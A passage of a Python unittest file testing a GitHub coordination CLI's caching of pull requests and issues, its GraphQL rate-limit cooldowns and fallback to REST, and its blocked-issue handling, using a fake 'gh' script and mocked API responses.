                remote, gh_cli="gh", repo_root=None, use_cache=False
            )
        self.assertIsNone(warn)
        self.assertEqual([n["number"] for n in nodes], [101, 102])
        self.assertEqual(seen_cursors, [None, "CUR_2"])

    def test_prs_backlog_shared_snapshot_cache_and_no_cache_bypass(self) -> None:
        """backlog reuses fresh prs open_prs_raw cache (25s TTL); --no-cache/--force bypasses."""
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            repo.mkdir(parents=True, exist_ok=True)
            subprocess.run(
                ["git", "-C", str(repo), "init", "-b", "main"], check=True, capture_output=True
            )
            subprocess.run(
                ["git", "-C", str(repo), "config", "user.email", "dev@example.com"],
                check=True,
                capture_output=True,
            )
            subprocess.run(
                ["git", "-C", str(repo), "config", "user.name", "Dev"],
                check=True,
                capture_output=True,
            )
            subprocess.run(
                [
                    "git",
                    "-C",
                    str(repo),
                    "remote",
                    "add",
                    "origin",
                    "https://github.com/acme/cache-demo.git",
                ],
                check=True,
                capture_output=True,
            )
            (repo / "README.md").write_text("# cache-demo\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(repo), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(repo), "commit", "-m", "chore: init"],
                check=True,
                capture_output=True,
            )
            head_sha = subprocess.check_output(
                ["git", "-C", str(repo), "rev-parse", "HEAD"], text=True
            ).strip()

            log_file = Path(tmp) / "gql_calls.log"
            fake_bin = Path(tmp) / "bin"
            fake_bin.mkdir(parents=True, exist_ok=True)
            fake_gh = fake_bin / "gh"
            fake_gh.write_text(
                "#!/usr/bin/env python3\n"
                "import json, pathlib, sys\n"
                "args = sys.argv[1:]\n"
                "q = ''\n"
                "for a in args:\n"
                "    if a.startswith('query='):\n"
                "        q = a[len('query='):]\n"
                f"log_p = pathlib.Path({str(log_file)!r})\n"
                "if 'pullRequests(' in q:\n"
                "    with log_p.open('a') as f: f.write('open_prs\\n')\n"
                "    print(json.dumps({'data': {'repository': {'pullRequests': {\n"
                "        'pageInfo': {'hasNextPage': False, 'endCursor': None},\n"
                "        'nodes': [{\n"
                "            'number': 77, 'title': 'feat: cache (#12)', 'body': 'Closes #12',\n"
                "            'url': 'https://github.com/acme/cache-demo/pull/77',\n"
                "            'isDraft': False, 'reviewDecision': 'APPROVED',\n"
                "            'mergeStateStatus': 'CLEAN', 'baseRefName': 'main',\n"
                f"            'headRefName': 'feat/12-cache', 'headRefOid': {head_sha!r},\n"
                "            'author': {'__typename': 'User', 'login': 'dev1'},\n"
                "            'assignees': {'nodes': []}, 'reviewRequests': {'nodes': []},\n"
                "            'commits': {'nodes': [{'commit': {\n"
                f"                'oid': {head_sha!r}, 'committedDate': '2026-11-14T00:00:00Z',\n"
                "                'statusCheckRollup': {\n"
                "                    'state': 'SUCCESS', 'contexts': {'nodes': []}\n"
                "                }\n"
                "            }}]},\n"
                "            'reviewThreads': {'nodes': []}, 'reviews': {'nodes': []},\n"
                "            'comments': {'nodes': []},\n"
                "            'files': {\n"
                "                'pageInfo': {'hasNextPage': False}, 'nodes': [{'path': 'a.py'}]\n"
                "            }\n"
                "        }]\n"
                "    }}}}))\n"
                "elif 'issues(' in q:\n"
                "    with log_p.open('a') as f: f.write('issues\\n')\n"
                "    print(json.dumps({'data': {'repository': {'issues': {\n"
                "        'pageInfo': {'hasNextPage': False, 'endCursor': None},\n"
                "        'nodes': [{\n"
                "            'id': 'I_12', 'number': 12, 'title': 'Add cache', 'body': '',\n"
                "            'milestone': None, 'assignees': {'nodes': []},\n"
                "            'labels': {'nodes': []}, 'parent': None, 'blockedBy': {'nodes': []}\n"
                "        }]\n"
                "    }}}}))\n"
                "else:\n"
                "    print(json.dumps({'data': {}}))\n",
                encoding="utf-8",
            )
            fake_gh.chmod(0o755)
            env = dict(os.environ)
            env["PATH"] = f"{str(fake_bin)}:{env.get('PATH', '')}"

            # 1. `prs --json` fetches open PRs via GraphQL (call #1) and caches open_prs_raw.
            prs_out = json.loads(
                subprocess.run(
                    [sys.executable, str(COORD_CLI_PATH), "--repo-dir", str(repo), "prs", "--json"],
                    env=env,
                    capture_output=True,
                    text=True,
                    check=True,
                ).stdout
            )
            self.assertEqual([p["number"] for p in prs_out], [77])

            # 2. Immediate `backlog --json` reuses cached open_prs_raw (no second open_prs GQL!).
            backlog_out = json.loads(
                subprocess.run(
                    [
                        sys.executable,
                        str(COORD_CLI_PATH),
                        "--repo-dir",
                        str(repo),
                        "backlog",
                        "--json",
                    ],
                    env=env,
                    capture_output=True,
                    text=True,
                    check=True,
                ).stdout
            )
            self.assertEqual([i["number"] for i in backlog_out["in_flight_pr"]], [12])
            calls_after_backlog = log_file.read_text(encoding="utf-8").splitlines()
            self.assertEqual(calls_after_backlog.count("open_prs"), 1)
            self.assertEqual(calls_after_backlog.count("issues"), 1)

            # 3. `backlog --json --no-cache` bypasses cache and queries open_prs again.
            subprocess.run(
                [
                    sys.executable,
                    str(COORD_CLI_PATH),
                    "--repo-dir",
                    str(repo),
                    "backlog",
                    "--json",
                    "--no-cache",
                ],
                env=env,
                capture_output=True,
                text=True,
                check=True,
            )
            calls_after_nocache = log_file.read_text(encoding="utf-8").splitlines()
            self.assertEqual(calls_after_nocache.count("open_prs"), 2)

            # 4. `prs --json --force` also bypasses cache.
            subprocess.run(
                [
                    sys.executable,
                    str(COORD_CLI_PATH),
                    "--repo-dir",
                    str(repo),
                    "prs",
                    "--json",
                    "--force",
                ],
                env=env,
                capture_output=True,
                text=True,
                check=True,
            )
            calls_after_force = log_file.read_text(encoding="utf-8").splitlines()
            self.assertEqual(calls_after_force.count("open_prs"), 3)

    def test_graphql_rate_limit_cooldown_skips_retries_and_routes_to_rest(self) -> None:
        """Recording graphql_cooldown_until routes subsequent calls straight to REST until reset."""
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            repo.mkdir(parents=True, exist_ok=True)
            remote = self.cli.RemoteRepoInfo(
                host="github.com",
                owner="acme",
                name="cool-demo",
            )
            reset_epoch = int(time.time()) + 300
            gql_calls = 0
            rest_calls: list[str] = []

            def fake_gql(query: str, **kwargs: Any) -> dict[str, Any]:
                nonlocal gql_calls
                gql_calls += 1
                raise self.cli.GraphQLRateLimitError(
                    "GraphQL: API rate limit already exceeded for user"
                )

            def fake_rest(gh_cli: str, endpoint: str, *, host: str = "github.com") -> Any:
                rest_calls.append(endpoint)
                if endpoint == "rate_limit":
                    remaining = 0 if gql_calls > 0 else 5000
                    return {
                        "resources": {
                            "graphql": {
                                "limit": 5000,
                                "remaining": remaining,
                                "reset": reset_epoch,
                            }
                        }
                    }
                if "/pulls?state=open" in endpoint:
                    return [
                        {
                            "number": 55,
                            "title": "feat: fallback test",
                            "head": {"ref": "feat/55", "sha": "abc1234"},
                            "base": {"ref": "main"},
                        }
                    ]
                return []

            with (
                mock.patch.object(self.cli, "gql", side_effect=fake_gql),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=fake_rest),
            ):
                # First call sees 1 open PR via REST, hits GraphQL, gets rate-limited,
                # queries rate_limit, records cooldown, and falls back to REST.
                nodes1, warn1 = self.cli._fetch_open_prs_with_fallback(
                    remote, gh_cli="gh", repo_root=repo, use_cache=False
                )
                self.assertEqual([n["number"] for n in nodes1], [55])
                self.assertIn("rate limit", warn1 or "")
                self.assertEqual(gql_calls, 1)
                self.assertIn("rate_limit", rest_calls)

                meta = self.cli.read_gh_meta_cache(repo)
                self.assertAlmostEqual(
                    float(meta["graphql_cooldown_until"]), float(reset_epoch), delta=1.0
                )

                # Second call (even with use_cache=False) skips GraphQL completely during cooldown.
                nodes2, warn2 = self.cli._fetch_open_prs_with_fallback(
                    remote, gh_cli="gh", repo_root=repo, use_cache=False
                )
                self.assertEqual([n["number"] for n in nodes2], [55])
                self.assertIn("cooldown", warn2 or "")
                self.assertEqual(
                    gql_calls, 1, "GraphQL must not be retried while cooldown is active"
                )

            # Once cooldown expires, GraphQL is retried and cleared on success.
            self.cli.update_gh_meta_cache(repo, graphql_cooldown_until=time.time() - 10.0)
            gql_recovered_calls = 0

            def fake_gql_ok(query: str, **kwargs: Any) -> dict[str, Any]:
                nonlocal gql_recovered_calls
                gql_recovered_calls += 1
                return {
                    "data": {
                        "rateLimit": {
                            "limit": 5000,
                            "remaining": 4800,
                            "resetAt": "2026-11-15T04:00:00Z",
                        },
                        "repository": {
                            "pullRequests": {
                                "pageInfo": {"hasNextPage": False, "endCursor": None},
                                "nodes": [{"number": 99}],
                            }
                        },
                    }
                }

            def fake_rest_recovered(gh_cli: str, endpoint: str, *, host: str = "github.com") -> Any:
                if endpoint == "rate_limit":
                    return {
                        "resources": {
                            "graphql": {
                                "limit": 5000,
                                "remaining": 4800,
                                "reset": int(time.time()) + 3000,
                            }
                        }
                    }
                if "/pulls?state=open" in endpoint:
                    return [{"number": 99, "head": {"ref": "feat/99", "sha": "def5678"}}]
                return []

            with (
                mock.patch.object(self.cli, "gql", side_effect=fake_gql_ok),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=fake_rest_recovered),
            ):
                nodes3, warn3 = self.cli._fetch_open_prs_with_fallback(
                    remote, gh_cli="gh", repo_root=repo, use_cache=False
                )
            self.assertEqual(gql_recovered_calls, 1)
            self.assertIsNone(warn3)
            self.assertEqual([n["number"] for n in nodes3], [99])
            self.assertIsNone(self.cli.read_gh_meta_cache(repo)["graphql_cooldown_until"])

    def test_fetch_pr_commit_sets_uses_rest_by_default_and_caches_60s(self) -> None:
        """_fetch_pr_commit_sets uses REST (zero GraphQL) and caches results for 60s on disk."""
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            repo.mkdir(parents=True, exist_ok=True)
            remote = self.cli.RemoteRepoInfo(
                host="github.com",
                owner="acme",
                name="wt-demo",
            )
            rest_endpoints: list[str] = []

            def fake_rest(gh_cli: str, endpoint: str, *, host: str = "github.com") -> Any:
                rest_endpoints.append(endpoint)
                if "state=open" in endpoint:
                    return [
                        {
                            "number": 21,
                            "head": {"ref": "feat/21-open", "sha": "aaa1111"},
                        }
                    ]
                if "state=closed" in endpoint:
                    return [
                        {
                            "number": 20,
                            "merged_at": "2026-11-14T00:00:00Z",
                            "merge_commit_sha": "mmm2222",
                            "head": {"ref": "feat/20-merged", "sha": "bbb2222"},
                        },
                        {
                            "number": 19,
                            "merged_at": None,
                            "head": {"ref": "feat/19-closed-unmerged", "sha": "ccc3333"},
                        },
                    ]
                return []

            with (
                mock.patch.object(
                    self.cli, "gql", side_effect=AssertionError("GraphQL must not be called")
                ),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=fake_rest),
            ):
                open_b, open_o, merged_o, merged_b = self.cli._fetch_pr_commit_sets(
                    remote, gh_cli="gh", repo_root=repo, use_cache=True
                )
                self.assertEqual(open_b, {"feat/21-open": 21})
                self.assertEqual(open_o, {"aaa1111": 21})
                self.assertEqual(merged_o, {"bbb2222", "mmm2222"})
                self.assertEqual(merged_b, {"feat/20-merged": 20})
                self.assertEqual(len(rest_endpoints), 2)
                # Open pull requests are read a full page at a time until the last page, so
                # a repo with more than one page of them is listed in full.
                self.assertTrue(
                    any("state=open" in e and "per_page=100&page=1" in e for e in rest_endpoints)
                )
                self.assertTrue(any("per_page=50" in e for e in rest_endpoints))

                # Second call within 60s hits disk cache (0 additional REST calls).
                open_b2, open_o2, merged_o2, merged_b2 = self.cli._fetch_pr_commit_sets(
                    remote, gh_cli="gh", repo_root=repo, use_cache=True
                )
                self.assertEqual(len(rest_endpoints), 2)
                self.assertEqual(
                    (open_b2, open_o2, merged_o2, merged_b2), (open_b, open_o, merged_o, merged_b)
                )

                # Bypassing cache re-queries REST.
                self.cli._fetch_pr_commit_sets(remote, gh_cli="gh", repo_root=repo, use_cache=False)
                self.assertEqual(len(rest_endpoints), 4)

    def test_zero_open_prs_rest_short_circuits_without_graphql(self) -> None:
        """When REST pulls?state=open returns [], skip GraphQL completely (0 GraphQL points)."""
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            repo.mkdir(parents=True, exist_ok=True)
            remote = self.cli.RemoteRepoInfo(host="github.com", owner="acme", name="empty-prs")
            rest_endpoints: list[str] = []

            def fake_rest(gh_cli: str, endpoint: str, *, host: str = "github.com") -> Any:
                rest_endpoints.append(endpoint)
                if "/pulls?state=open" in endpoint:
                    return []
                raise AssertionError(f"Unexpected REST call: {endpoint}")

            with (
                mock.patch.object(
                    self.cli, "gql", side_effect=AssertionError("GraphQL must not be called")
                ),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=fake_rest),
            ):
                nodes, warn = self.cli._fetch_open_prs_with_fallback(
                    remote, gh_cli="gh", repo_root=repo, use_cache=False
                )
            self.assertEqual(nodes, [])
            self.assertIsNone(warn)
            self.assertEqual(len(rest_endpoints), 1)
            self.assertIn("/pulls?state=open", rest_endpoints[0])

    def test_proactive_graphql_budget_floor_and_inline_rate_limit_observation(self) -> None:
        """Remaining below floor switches proactively to REST via /rate_limit or rateLimit."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "repo"
            root.mkdir(parents=True, exist_ok=True)
            init_git_repo(root, "https://github.com/acme-org/widget-api.git")
            reset_epoch = int(time.time()) + 600
            rest_calls: list[str] = []

            def fake_rest_low(gh_cli: str, endpoint: str, *, host: str = "github.com") -> Any:
                rest_calls.append(endpoint)
                if endpoint == "rate_limit":
                    return {
                        "resources": {
                            "graphql": {
                                "limit": 5000,
                                "remaining": 840,
                                "reset": reset_epoch,
                            }
                        }
                    }
                if "/pulls?state=open" in endpoint:
                    return [
                        {
                            "number": 71,
                            "title": "feat: low budget test",
                            "draft": True,
                            "html_url": "https://github.com/acme-org/widget-api/pull/71",
                            "head": {"ref": "feat/71", "sha": "aaa7171"},
                            "base": {"ref": "main"},
                        }
                    ]
                if "/issues?state=open" in endpoint:
                    return [
                        {
                            "number": 12,
                            "title": "Ready task",
                            "body": "Work item",
                            "state": "open",
                            "labels": [{"name": "ready-for-agent"}],
                            "assignees": [],
                            "html_url": "https://github.com/acme-org/widget-api/issues/12",
                        }
                    ]
                return []

            # Part A: Pre-query /rate_limit probe detects 840/5000 (< 1000 default floor)
            # -> backlog skips GraphQL completely and emits ONE deduplicated warning with reset ETA.
            buf = io.StringIO()
            with (
                mock.patch.object(
                    self.cli, "gql", side_effect=AssertionError("GraphQL must not be called")
                ),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=fake_rest_low),
                redirect_stdout(buf),
            ):
                rc = self.cli.main(["--repo-dir", str(root), "backlog", "--json"])
            self.assertEqual(rc, 0)
            out = json.loads(buf.getvalue())
            warn = out.get("board_warning") or ""
            self.assertIn("GraphQL paused at 840/5000 remaining", warn)
            self.assertIn("resets in", warn)
            self.assertEqual(warn.count("GraphQL paused at"), 1)
            self.assertEqual([i["number"] for i in out["dispatchable_ready"]], [12])

            # Part B: Inline GraphQL `rateLimit` below floor activates cooldown for next call.
            repo2 = Path(tmp) / "repo2"
            repo2.mkdir(parents=True, exist_ok=True)
            remote2 = self.cli.RemoteRepoInfo(host="github.com", owner="acme", name="inline-rl")
            reset_iso = datetime.fromtimestamp(time.time() + 900, tz=timezone.utc).strftime(
                "%Y-%m-%dT%H:%M:%SZ"
            )
            gql_calls = 0

            def fake_gql_inline(query: str, **kwargs: Any) -> dict[str, Any]:
                nonlocal gql_calls
                gql_calls += 1
                return {
                    "data": {
                        "rateLimit": {
                            "limit": 5000,
                            "remaining": 900,
                            "resetAt": reset_iso,
                        },
                        "repository": {
                            "pullRequests": {
                                "pageInfo": {"hasNextPage": False, "endCursor": None},
                                "nodes": [{"number": 81}],
                            }
                        },
                    }
                }

            def fake_rest_inline(gh_cli: str, endpoint: str, *, host: str = "github.com") -> Any:
                if endpoint == "rate_limit":
                    return {
                        "resources": {
                            "graphql": {
                                "limit": 5000,
                                "remaining": 1500,
                                "reset": int(time.time()) + 900,
                            }
                        }
                    }
                if "/pulls?state=open" in endpoint:
                    return [
                        {
                            "number": 81,
                            "title": "feat: inline rl",
                            "head": {"ref": "feat/81", "sha": "bbb8181"},
                            "base": {"ref": "main"},
                        }
                    ]
                return []

            with (
                mock.patch.object(self.cli, "gql", side_effect=fake_gql_inline),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=fake_rest_inline),
            ):
                nodes1, warn1 = self.cli._fetch_open_prs_with_fallback(
                    remote2, gh_cli="gh", repo_root=repo2, use_cache=False
                )
                self.assertEqual([n["number"] for n in nodes1], [81])
                self.assertIsNone(warn1)
                self.assertEqual(gql_calls, 1)

                # Next call immediately respects the observed 900/5000 floor without GraphQL.
                nodes2, warn2 = self.cli._fetch_open_prs_with_fallback(
                    remote2, gh_cli="gh", repo_root=repo2, use_cache=False
                )
                self.assertEqual([n["number"] for n in nodes2], [81])
                self.assertEqual(gql_calls, 1)
                self.assertIn("GraphQL paused at 900/5000 remaining", warn2 or "")

    def test_shared_per_host_graphql_quota_cache_propagates_across_repos(self) -> None:
        """Recording GraphQL low budget/cooldown in Repo A shields Repo B on the same host."""
        with tempfile.TemporaryDirectory() as tmp:
            shared_dir = Path(tmp) / "shared-quota-cache"
            repo_a = Path(tmp) / "repo-a"
            repo_b = Path(tmp) / "repo-b"
            repo_a.mkdir(parents=True, exist_ok=True)
            repo_b.mkdir(parents=True, exist_ok=True)
            remote_b = self.cli.RemoteRepoInfo(host="github.com", owner="acme", name="repo-b")
            reset_epoch = time.time() + 1200

            with mock.patch.dict(os.environ, {"COORD_SHARED_CACHE_DIR": str(shared_dir)}):
                self.cli._persist_graphql_quota_state(
                    repo_a,
                    host="github.com",
                    cooldown_until=reset_epoch,
                    cooldown_reason="low_budget",
                    remaining=650,
                    limit=5000,
                    reset_at=reset_epoch,
                )
                shared_file = shared_dir / "gh_quota_github.com.json"
                self.assertTrue(shared_file.is_file())

                def fake_rest_b(gh_cli: str, endpoint: str, *, host: str = "github.com") -> Any:
                    if "/pulls?state=open" in endpoint:
                        return [
                            {
                                "number": 91,
                                "title": "feat: repo b",
                                "head": {"ref": "feat/91", "sha": "ccc9191"},
                                "base": {"ref": "main"},
                            }
                        ]
                    return []

                with (
                    mock.patch.object(
                        self.cli, "gql", side_effect=AssertionError("Repo B must skip GraphQL")
                    ),
                    mock.patch.object(self.cli, "gh_rest_json", side_effect=fake_rest_b),
                ):
                    nodes, warn = self.cli._fetch_open_prs_with_fallback(
                        remote_b, gh_cli="gh", repo_root=repo_b, use_cache=False
                    )
                self.assertEqual([n["number"] for n in nodes], [91])
                self.assertIn("GraphQL paused at 650/5000 remaining", warn or "")

    def test_ticket_and_pitfalls_are_rest_and_cache_first_and_respect_cooldown(self) -> None:
        """ticket and pitfalls --issue use cache/REST first and skip GraphQL on cooldown."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "repo"
            root.mkdir(parents=True, exist_ok=True)
            init_git_repo(root, "https://github.com/acme-org/widget-api.git")
            pitfalls_path = root / ".agents" / "coordinator" / "review-pitfalls.md"
            pitfalls_path.parent.mkdir(parents=True, exist_ok=True)
            pitfalls_path.write_text(
                "# Pitfalls\n\n"
                "## Repo-Wide\n"
                "- Always run formatters.\n\n"
                "## Webhooks (`area:webhooks`)\n"
                "- Reject expired replay timestamps.\n\n"
                "## Warehouse (`area:warehouse`)\n"
                "- Never drop live columns.\n",
                encoding="utf-8",
            )

            rest_calls: list[str] = []

            def fake_rest_issue(gh_cli: str, endpoint: str, *, host: str = "github.com") -> Any:
                rest_calls.append(endpoint)
                if endpoint == "repos/acme-org/widget-api/issues/42":
                    return {
                        "number": 42,
                        "title": "REST ticket title",
                        "body": "Body text",
                        "state": "open",
                        "labels": [{"name": "area:webhooks"}],
                        "assignees": [{"login": "alice"}],
                        "milestone": {"title": "v1"},
                        "html_url": "https://github.com/acme-org/widget-api/issues/42",
                    }
                raise RuntimeError("rest unavailable")

            # 1. ticket 42 uses REST directly (0 GraphQL calls).
            buf_t = io.StringIO()
            with (
                mock.patch.object(
                    self.cli, "gql", side_effect=AssertionError("ticket must use REST first")
                ),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=fake_rest_issue),
                redirect_stdout(buf_t),
            ):
                rc_t = self.cli.main(["--repo-dir", str(root), "ticket", "42", "--json"])
            self.assertEqual(rc_t, 0)
            t_out = json.loads(buf_t.getvalue())
            self.assertEqual(t_out["title"], "REST ticket title")
            self.assertEqual(t_out["labels"], ["area:webhooks"])
            self.assertEqual(rest_calls, ["repos/acme-org/widget-api/issues/42"])

            # 2. pitfalls --issue 42 uses REST when not cached (0 GraphQL calls).
            buf_p1 = io.StringIO()
            with (
                mock.patch.object(
                    self.cli, "gql", side_effect=AssertionError("pitfalls must use REST first")
                ),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=fake_rest_issue),
                redirect_stdout(buf_p1),
            ):
                rc_p1 = self.cli.main(
                    ["--repo-dir", str(root), "pitfalls", "--issue", "42", "--json"]
                )
            self.assertEqual(rc_p1, 0)
            p1_out = json.loads(buf_p1.getvalue())
            self.assertEqual(p1_out["areas"], ["area:webhooks"])
            self.assertIn("Reject expired replay timestamps.", p1_out["markdown"])
            self.assertNotIn("Never drop live columns.", p1_out["markdown"])

            # 3. pitfalls --issue 77 hits gh_meta_cache.json with ZERO network calls.
            self.cli.update_gh_meta_cache(
                root,
                issues={
                    "77": {
                        "number": 77,
                        "title": "Cached issue",
                        "state": "OPEN",
                        "labels": ["area:warehouse"],
                    }
                },
            )
            buf_p2 = io.StringIO()
            with (
                mock.patch.object(
                    self.cli, "gql", side_effect=AssertionError("must use local cache")
                ),
                mock.patch.object(
                    self.cli, "gh_rest_json", side_effect=AssertionError("must use local cache")
                ),
                redirect_stdout(buf_p2),
            ):
                rc_p2 = self.cli.main(
                    ["--repo-dir", str(root), "pitfalls", "--issue", "77", "--json"]
                )
            self.assertEqual(rc_p2, 0)
            p2_out = json.loads(buf_p2.getvalue())
            self.assertEqual(p2_out["areas"], ["area:warehouse"])
            self.assertIn("Never drop live columns.", p2_out["markdown"])

            # 4. When REST fails during active GraphQL cooldown, pitfalls skips GraphQL cleanly.
            self.cli.update_gh_meta_cache(
                root,
                graphql_cooldown_until=time.time() + 600,
                graphql_cooldown_reason="rate_limit",
            )
            buf_p3 = io.StringIO()
            with (
                mock.patch.object(
                    self.cli, "gql", side_effect=AssertionError("must skip GraphQL on cooldown")
                ),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=_offline_rest),
                redirect_stdout(buf_p3),
            ):
                rc_p3 = self.cli.main(
                    ["--repo-dir", str(root), "pitfalls", "--issue", "99", "--json"]
                )
            self.assertEqual(rc_p3, 0)
            p3_out = json.loads(buf_p3.getvalue())
            self.assertIn("Reject expired replay timestamps.", p3_out["markdown"])
            self.assertIn("Never drop live columns.", p3_out["markdown"])

    def test_merge_board_warnings_deduplicates_graphql_banners_with_reset_eta(self) -> None:
        """_merge_board_warnings collapses duplicate GraphQL warnings with reset ETA."""
        now_ts = time.time()
        state = {
            "active": True,
            "reason": "rate_limit",
            "until": now_ts + 900,
            "remaining": 0,
            "limit": 5000,
            "reset_at": now_ts + 900,
        }
        w_pr = self.cli._format_graphql_fallback_warning(state, now_ts=now_ts)
        w_issues = self.cli._format_graphql_fallback_warning(state, now_ts=now_ts)
        w_proj = (
            "GraphQL rate limit cooldown active — skipping Projects V2 board query "
            "and using REST fallback."
        )
        merged = self.cli._merge_board_warnings(w_pr, w_proj, w_issues, "Custom notice")
        self.assertIsNotNone(merged)
        assert merged is not None
        self.assertEqual(merged.count("GraphQL rate limit cooldown active"), 1)
        self.assertIn("resets in", merged)
        self.assertIn("Custom notice", merged)

    def test_rest_issue_dependencies_and_parent_url_preserved_in_ticket_and_backlog(self) -> None:
        """REST ticket & backlog preserve parent_issue_url and native blockedBy with 0 GraphQL."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "repo"
            root.mkdir(parents=True, exist_ok=True)
            init_git_repo(root, "https://github.com/acme-org/widget-api.git")
            rest_calls: list[str] = []

            def fake_rest(gh_cli: str, endpoint: str, *, host: str = "github.com") -> Any:
                rest_calls.append(endpoint)
                if endpoint == "rate_limit":
                    return {
                        "resources": {
                            "graphql": {
                                "limit": 5000,
                                "remaining": 4900,
                                "reset": int(time.time()) + 3000,
                            }
                        }
                    }
                if "/pulls?state=open" in endpoint:
                    return []
                if endpoint == "repos/acme-org/widget-api/issues/8":
                    return {
                        "number": 8,
                        "title": "Blocked child task",
                        "body": "No text blocker in body.",
                        "state": "open",
                        "parent_issue_url": "https://api.github.com/repos/acme-org/widget-api/issues/2",
                        "issue_dependencies_summary": {
                            "blocked_by": 1,
                            "total_blocked_by": 2,
                        },
                        "labels": [{"name": "ready-for-agent"}],
                        "assignees": [],
                        "html_url": "https://github.com/acme-org/widget-api/issues/8",
                    }
                if (
                    endpoint
                    == "repos/acme-org/widget-api/issues/8/dependencies/blocked_by?per_page=100"
                ):
                    return [
                        {"number": 6, "state": "open"},
                        {"number": 5, "state": "closed"},
                    ]
                if "/issues?state=open" in endpoint:
                    return [
                        {
                            "number": 6,
                            "title": "Unblocked foundation task",
                            "body": "Ready now.",
                            "state": "open",
                            "parent_issue_url": "https://api.github.com/repos/acme-org/widget-api/issues/2",
                            "issue_dependencies_summary": {
                                "blocked_by": 0,
                                "total_blocked_by": 0,
                            },
                            "labels": [{"name": "ready-for-agent"}],
                            "assignees": [],
                            "html_url": "https://github.com/acme-org/widget-api/issues/6",
                        },
                        {
                            "number": 8,
                            "title": "Blocked child task",
                            "body": "No text blocker in body.",
                            "state": "open",
                            "parent_issue_url": "https://api.github.com/repos/acme-org/widget-api/issues/2",
                            "issue_dependencies_summary": {
                                "blocked_by": 1,
                                "total_blocked_by": 2,
                            },
                            "labels": [{"name": "ready-for-agent"}],
                            "assignees": [],
                            "html_url": "https://github.com/acme-org/widget-api/issues/8",
                        },
                    ]
                raise AssertionError(f"Unexpected REST endpoint: {endpoint}")

            # 1. ticket 8 --json uses REST (0 GraphQL) and preserves epic=2 + open blocked_by=[6].
            buf_t = io.StringIO()
            with (
                mock.patch.object(
                    self.cli, "gql", side_effect=AssertionError("ticket must use 0 GraphQL")
                ),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=fake_rest),
                redirect_stdout(buf_t),
            ):
                rc_t = self.cli.main(["--repo-dir", str(root), "ticket", "8", "--json"])
            self.assertEqual(rc_t, 0)
            t_out = json.loads(buf_t.getvalue())
            self.assertEqual(t_out["epic"], 2)
            self.assertEqual(t_out["blocked_by"], [6])

            # 2. Steady-state backlog --json uses REST-first (0 GraphQL!) and keeps #8 in blocked.
            rest_calls.clear()
            buf_b1 = io.StringIO()
            with (
                mock.patch.object(
                    self.cli, "gql", side_effect=AssertionError("backlog must use 0 GraphQL")
                ),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=fake_rest),
                redirect_stdout(buf_b1),
            ):
                rc_b1 = self.cli.main(["--repo-dir", str(root), "backlog", "--json"])
            self.assertEqual(rc_b1, 0)
            b1 = json.loads(buf_b1.getvalue())
            self.assertEqual([i["number"] for i in b1["dispatchable_ready"]], [6])
            self.assertEqual(b1["dispatchable_ready"][0]["epic"], 2)
            self.assertEqual([i["number"] for i in b1["blocked"]], [8])
            self.assertEqual(b1["blocked"][0]["epic"], 2)
            self.assertEqual(b1["blocked"][0]["open_blockers"], [6])
            # Only issue #8 (blocked_by > 0) triggered /dependencies/blocked_by; #6 did NOT.
            dep_calls = [ep for ep in rest_calls if "/dependencies/blocked_by" in ep]
            self.assertEqual(
                dep_calls,
                ["repos/acme-org/widget-api/issues/8/dependencies/blocked_by?per_page=100"],
            )

            # 3. Under active low-budget cooldown, backlog --json STILL keeps #8 blocked (never
            #    leaks into dispatchable_ready!).
            self.cli.update_gh_meta_cache(
                root,
                graphql_cooldown_until=time.time() + 600,
                graphql_cooldown_reason="low_budget",
                graphql_remaining=750,
                graphql_limit=5000,
            )
            buf_b2 = io.StringIO()
            with (
                mock.patch.object(
                    self.cli, "gql", side_effect=AssertionError("cooldown must skip GraphQL")
                ),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=fake_rest),
                redirect_stdout(buf_b2),
            ):
                rc_b2 = self.cli.main(["--repo-dir", str(root), "backlog", "--json"])
            self.assertEqual(rc_b2, 0)
            b2 = json.loads(buf_b2.getvalue())
            self.assertEqual([i["number"] for i in b2["dispatchable_ready"]], [6])
            self.assertEqual([i["number"] for i in b2["blocked"]], [8])
            self.assertIn("GraphQL paused at 750/5000 remaining", b2.get("board_warning") or "")


class QuotaWindowsAndGraphqlBudgetGuardTests(unittest.TestCase):
    """v0.3.5: weekly + five-hour quota windows, Projects V2 budget guards, cache isolation."""

    @classmethod
    def setUpClass(cls) -> None:
        cls.cli = load_coord_cli()

    def test_repo_root_none_never_reads_home_quota_cache(self) -> None:
        """repo_root=None ignores an active cooldown file under Path.home()."""
        with tempfile.TemporaryDirectory() as tmp:
            fake_home = Path(tmp) / "home"
            cache_dir = fake_home / ".cache" / "swarm-coordinator"
            cache_dir.mkdir(parents=True)
            (cache_dir / "gh_quota_github.com.json").write_text(
                json.dumps(
                    {
                        "host": "github.com",
                        "cooldown_until": time.time() + 900,
                        "cooldown_reason": "low_budget",
                        "remaining": 370,
                        "limit": 5000,
                        "reset_at": time.time() + 900,
                        "updated_at": time.time(),
                    }
                ),
                encoding="utf-8",
            )
            env = {k: v for k, v in os.environ.items() if k != "COORD_SHARED_CACHE_DIR"}
            with (
                mock.patch.dict(os.environ, env, clear=True),
                mock.patch.object(Path, "home", return_value=fake_home),
            ):
                self.assertIsNone(self.cli._shared_quota_cache_paths("github.com", repo_root=None))
                state = self.cli._get_graphql_cooldown_state(None, host="github.com")
                self.assertFalse(state["active"])
                self.assertIsNone(state["remaining"])

